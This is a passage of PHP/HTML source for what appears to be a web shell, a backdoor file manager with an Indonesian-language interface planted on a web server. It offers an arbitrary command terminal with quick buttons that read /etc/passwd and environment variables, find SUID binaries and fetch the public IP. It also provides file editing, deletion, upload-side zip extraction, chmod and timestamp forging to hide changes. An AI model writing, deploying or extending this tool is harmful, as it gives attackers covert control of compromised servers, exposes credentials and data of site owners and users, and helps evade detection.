<!-- ==================== TERMINAL CMD SECTION ==================== -->
<div class="term-container" id="termContainer" style="display:none">
    <div class="term-header">
        <h3>⚡ TERMINAL CMD — MULTI-TECHNIQUE EXECUTION</h3>
        <div>
            <button onclick="termClear()" style="background:#1a1a1a;padding:4px 10px;font-size:11px">Clear</button>
            <button onclick="document.getElementById('termContainer').style.display='none';document.querySelectorAll('.toolbar button').forEach(b=>b.classList.remove('active'))" style="background:#1a1a1a;padding:4px 10px;font-size:11px;margin-left:5px">✕</button>
        </div>
    </div>

    <div class="term-info">
        <strong>Exec Techniques:</strong>
        <?php $execInfo = axi_exec_info(); foreach($execInfo as $fn=>$ok): ?>
            <span class="exec-badge <?php echo $ok?'exec-ok':'exec-no'; ?>">
                <?php echo $fn; ?>: <?php echo $ok?'ON':'OFF'; ?>
            </span>
        <?php endforeach; ?>
    </div>

    <div class="term-quick">
        <button onclick="termQuick('whoami')">whoami</button>
        <button onclick="termQuick('id')">id</button>
        <button onclick="termQuick('uname -a')">uname -a</button>
        <button onclick="termQuick('ls -la')">ls -la</button>
        <button onclick="termQuick('pwd')">pwd</button>
        <button onclick="termQuick('cat /etc/passwd')">/etc/passwd</button>
        <button onclick="termQuick('ps aux')">ps aux</button>
        <button onclick="termQuick('netstat -tulpn')">netstat</button>
        <button onclick="termQuick('ifconfig')">ifconfig</button>
        <button onclick="termQuick('df -h')">df -h</button>
        <button onclick="termQuick('free -m')">free -m</button>
        <button onclick="termQuick('env')">env</button>
        <button onclick="termQuick('find / -perm -4000 -type f 2>/dev/null')">SUID</button>
        <button onclick="termQuick('cat /proc/version')">kernel</button>
        <button onclick="termQuick('curl ifconfig.me')">IP public</button>
        <button onclick="termQuick('php -v')">php -v</button>
    </div>

    <div class="term-body" id="termOutput">
        <?php if($cmdOutput !== null): ?>
            <div class="term-output"><?php echo htmlspecialchars($cmdOutput); ?></div>
            <?php if(!empty($cmdError)): ?>
                <div class="term-output term-error">ERROR: <?php echo htmlspecialchars($cmdError); ?></div>
            <?php endif; ?>
        <?php else: ?>
            <div style="color:#3a5a2f">// Terminal ready. Ketik command di bawah atau klik quick command.</div>
        <?php endif; ?>
    </div>

    <form method="post" id="cmdForm">
        <div class="term-form">
            <span class="term-prompt">$</span>
            <input type="text" name="cmd_cwd" class="term-cwd" value="<?php echo htmlspecialchars($real, ENT_QUOTES); ?>" placeholder="Working directory (opsional)">
            <input type="text" name="cmd_input" id="cmdInput" class="term-input" placeholder="Masukkan command... (contoh: ls -la)" autocomplete="off" autofocus>
            <button type="submit" name="cmd_run" class="term-btn">RUN ▶</button>
        </div>
    </form>
</div>

<?php if(!empty($scanResults)): ?>
<div id="scanResults" style="display:block; margin-top:20px;">
    <h3>📊 Hasil Scanning File Sensitif</h3>
    <p style="font-size:12px;color:#7a8a64;">Total ditemukan: <?php echo count($scanResults); ?> item</p>
    <table class="scan-result-table">
        <tr class="scan-header"><th>Nama File</th><th>Tipe</th><th>Ukuran</th><th>Modified</th><th>Risk Level</th><th>Deteksi</th><th>Aksi</th></tr>
        <?php foreach($scanResults as $index => $result): ?>
        <tr class="risk-<?php echo strtolower($result['risk_level']); ?>">
            <td><strong><?php echo htmlspecialchars($result['name']); ?></strong><br>
                <small style="color:#7a8a64; font-size:11px;"><?php echo htmlspecialchars($result['path']); ?></small>
                <button onclick="showScanDetails(<?php echo $index; ?>)" style="margin-left:5px;background:transparent;border:1px solid #444;color:#aaa;padding:1px 5px;font-size:10px;cursor:pointer">Details</button>
            </td>
            <td><?php echo $result['type']; ?></td>
            <td><?php echo $result['size']; ?></td>
            <td><?php echo $result['modified']; ?></td>
            <td><b><?php echo $result['risk_level']; ?></b></td>
            <td>
                <?php if($result['name_suspicious']): ?><span style="color:#a3e635">Nama</span><?php endif; ?>
                <?php if($result['content_suspicious']): ?><?php if($result['name_suspicious']) echo '+'; ?><span style="color:#facc15">Konten</span><?php endif; ?>
            </td>
            <td>
                <?php if($result['type'] == 'File'): ?>
                <form method="post" style="display:inline;">
                    <input type="hidden" name="scan_file_path" value="<?php echo htmlspecialchars($result['full_path']); ?>">
                    <button type="submit" name="delete_scan_result" onclick="return confirm('Hapus file ini?\n<?php echo addslashes($result['path']); ?>')" style="background:#a3e635;color:#000;padding:3px 8px;font-size:12px;margin:2px">Hapus</button>
                </form>
                <a href="?path=<?php echo urlencode(dirname($result['full_path'])); ?>&edit=<?php echo urlencode($result['full_path']); ?>" style="background:#a3e635;color:#000;padding:3px 8px;font-size:12px;border-radius:4px;margin:2px;display:inline-block">Edit</a>
                <?php else: ?>
                <a href="?path=<?php echo urlencode($result['full_path']); ?>" style="background:#1a1a1a;color:#e8f0ec;padding:3px 8px;font-size:12px;border-radius:4px;margin:2px;display:inline-block">Buka</a>
                <?php endif; ?>
            </td>
        </tr>
        <tr id="scan-details-<?php echo $index; ?>" style="display:none;background:#0a0a0a;">
            <td colspan="7" style="padding:10px;">
                <div style="font-size:12px;">
                    <strong>Detail Deteksi:</strong><br>
                    <?php if($result['name_suspicious']): ?>• <span style="color:#a3e635">Nama mencurigakan:</span> Cocok dengan pola <?php echo htmlspecialchars($result['matched_pattern']); ?><br><?php endif; ?>
                    <?php if($result['content_suspicious'] && !empty($result['found_keywords'])): ?>• <span style="color:#facc15">Keyword ditemukan:</span> <?php echo implode(', ', array_slice($result['found_keywords'], 0, 5)); ?><?php if(count($result['found_keywords']) > 5): ?>... (total: <?php echo count($result['found_keywords']); ?>)<?php endif; ?><br><?php endif; ?>
                    • <span style="color:#a3e635">Path lengkap:</span> <?php echo htmlspecialchars($result['full_path']); ?>
                </div>
            </td>
        </tr>
        <?php endforeach; ?>
    </table>
</div>
<?php endif; ?>

<form method="post" style="margin-top:20px">
<button type="submit" name="delete_selected" onclick="return confirm('Delete selected?')">Delete Selected</button>
<input type="text" name="zip_name" placeholder="selected-YYYYMMDD-HHMMSS.zip" style="margin-left:10px;padding:6px 8px;background:#000;color:#e8f0ec;border:1px solid #262626;border-radius:5px">
<button type="submit" name="zip_selected">ZIP Selected</button>

<?php
if($zipStatus==="success")  echo '<div class="alert-success">✔ ZIP created</div>';
elseif($zipStatus==="error") echo '<div class="alert-error">✖ ZIP failed</div>';
elseif($zipStatus==="nozip")echo '<div class="alert-error">✖ ZipArchive tidak tersedia</div>';
if($extractStatus==="success")  echo '<div class="alert-success">✔ ZIP extracted</div>';
elseif($extractStatus==="error") echo '<div class="alert-error">✖ Extract failed</div>';
?>

<table>
<tr><th><input type="checkbox" onclick="toggle(this)"></th><th>Name</th><th>Size</th><th>Last Modified</th><th>Mod Date</th><th>Perms</th><th>Download</th><th>Rename</th><th>Delete</th><th>Extract</th></tr>

<?php
$scan=scandir($path);
$dirs=array();$files=array();
foreach($scan as $f){
    if($f=="."||$f=="..")continue;
    is_dir("$path/$f") ? $dirs[]=$f : $files[]=$f;
}
sort($dirs); sort($files);
$all=array_merge($dirs,$files);

foreach($all as $f):
$full="$path/$f";
$isDir=is_dir($full);
$size=$isDir?"-":round(@filesize($full)/1024,2)." KB";
$publicUrl = !$isDir ? axi_public_url($full) : null;
$isEditable = (!$isDir && is_writable($full));
$perms = @fileperms($full) ? substr(sprintf('%o', fileperms($full)), -4) : '0000';
?>
<tr>
<td><input type="checkbox" name="selected[]" value="<?php echo htmlspecialchars($f); ?>"></td>
<td>
<?php
$icon = $isDir ? "📁" : (preg_match('/\.(php|html|js|css)$/i', $f) ? "🖥️" : "📄");
echo $icon . " ";
?>
<?php if($isDir): ?>
    <a href="?path=<?php echo urlencode($full); ?>"><strong><?php echo htmlspecialchars($f); ?></strong></a>
<?php else: ?>
    <?php if($publicUrl): ?>
        <a href="<?php echo htmlspecialchars($publicUrl, ENT_QUOTES); ?>" target="_blank" rel="noopener noreferrer" title="Buka file langsung"><strong><?php echo htmlspecialchars($f); ?></strong></a>
        <?php if($isEditable): ?>
            <a href="?path=<?php echo urlencode($path); ?>&edit=<?php echo urlencode($full); ?>" style="margin-left:8px;font-size:11px;color:#a3e635" title="Edit source file">[Edit]</a>
        <?php endif; ?>
    <?php elseif($isEditable): ?>
        <a href="?path=<?php echo urlencode($path); ?>&edit=<?php echo urlencode($full); ?>"><strong><?php echo htmlspecialchars($f); ?></strong></a>
    <?php else: ?>
        <span class="lock-icon">🔒</span><span class="not-editable"><strong><?php echo htmlspecialchars($f); ?></strong></span>
    <?php endif; ?>
<?php endif; ?>
</td>
<td><?php echo $size; ?></td>
<td><?php echo date("Y-m-d H:i:s", @filemtime($full)); ?></td>
<td>
<a href="#" onclick="dateBox('<?php echo htmlspecialchars($f,ENT_QUOTES); ?>');return false;" style="color:#a3e635;">Mod Date</a>
<div id="dt_<?php echo htmlspecialchars($f,ENT_QUOTES); ?>" style="display:none;margin-top:5px">
    <form method="post">
        <input type="hidden" name="target_file" value="<?php echo htmlspecialchars($f); ?>">
        <input name="new_date_str" value="<?php echo date("Y-m-d H:i:s", @filemtime($full)); ?>" style="width:130px;font-size:11px;padding:3px;background:#000;color:#bef264;border:1px solid #262626;border-radius:4px;">
        <button type="submit" name="changedate_btn" style="padding:2px 6px;font-size:10px;background:#a3e635;color:#000;">OK</button>
    </form>
</div>
</td>
<td>
<a href="#" onclick="chmodBox('<?php echo htmlspecialchars($f,ENT_QUOTES); ?>');return false;" style="color:#c084fc;" title="Change Permissions"><?php echo $perms; ?></a>
<div id="ch_<?php echo htmlspecialchars($f,ENT_QUOTES); ?>" style="display:none;margin-top:5px">
    <form method="post">
        <input type="hidden" name="target_file" value="<?php echo htmlspecialchars($f); ?>">
        <input name="new_perms" value="<?php echo $perms; ?>" style="width:50px;font-size:11px;padding:3px;background:#000;color:#bef264;border:1px solid #262626;border-radius:4px;" placeholder="0755">
        <button type="submit" name="chmod_btn" style="padding:2px 6px;font-size:10px;background:#a3e635;color:#000;">OK</button>
    </form>
</div>
</td>
<td><?php echo $isDir ? '-' : '<a href="?path='.urlencode($path).'&download='.urlencode($f).'">Download</a>'; ?></td>
<td>
<a href="#" onclick="renameBox('<?php echo htmlspecialchars($f,ENT_QUOTES); ?>');return false;">Rename</a>
<div id="rn_<?php echo htmlspecialchars($f,ENT_QUOTES); ?>" style="display:none;margin-top:5px">
    <form method="post">
        <input type="hidden" name="oldname" value="<?php echo htmlspecialchars($f); ?>">
        <input name="newname" value="<?php echo htmlspecialchars($f); ?>" style="background:#000;color:#e8f0ec;border:1px solid #262626;border-radius:4px;padding:3px">
        <button type="submit" name="renamefile">OK</button>
    </form>
</div>
</td>
<td><a href="?path=<?php echo urlencode($path); ?>&delete=<?php echo urlencode($f); ?>" onclick="return confirm('Delete?')">Delete</a></td>
<td>
<?php
$ext=strtolower(pathinfo($f,PATHINFO_EXTENSION));
echo (!$isDir && $ext=='zip') ? '<a href="?path='.urlencode($path).'&extract='.urlencode($f).'" onclick="return confirm(\'Extract here?\')">Extract</a>' : '-';
?>
</td>
</tr>
<?php endforeach; ?>
</table>
</form>

<?php if(isset($_GET['edit'])):
$ef=$_GET['edit'];
$content=htmlspecialchars(@file_get_contents($ef));
?>
<div id="editModal" class="modal-overlay"><div class="modal-box">
<h3 style="color:#a3e635">Editing: <?php echo htmlspecialchars($ef); ?></h3>
<?php if($saveStatus==="success"): ?><div class="alert-success">✔ File saved</div>
<?php elseif($saveStatus==="error"): ?><div class="alert-error">✖ Save failed</div><?php endif; ?>
<form method="post">
<input type="hidden" name="filepath" value="<?php echo htmlspecialchars($ef); ?>">
<textarea name="content" style="width:100%;height:70vh;background:#000;color:#bef264;border:1px solid #262626;border-radius:6px;padding:10px;font-family:'JetBrains Mono',monospace;font-size:13px"><?php echo $content; ?></textarea>
<div style="text-align:right;margin-top:8px">
<button type="submit" name="savefile" style="background:#a3e635;color:#000">Save</button>
<button type="button" onclick="closeEdit()" style="background:#1a1a1a;color:#e8f0ec">Close</button>
</div>
</form>
</div></div>
<?php endif; ?>

</body></html>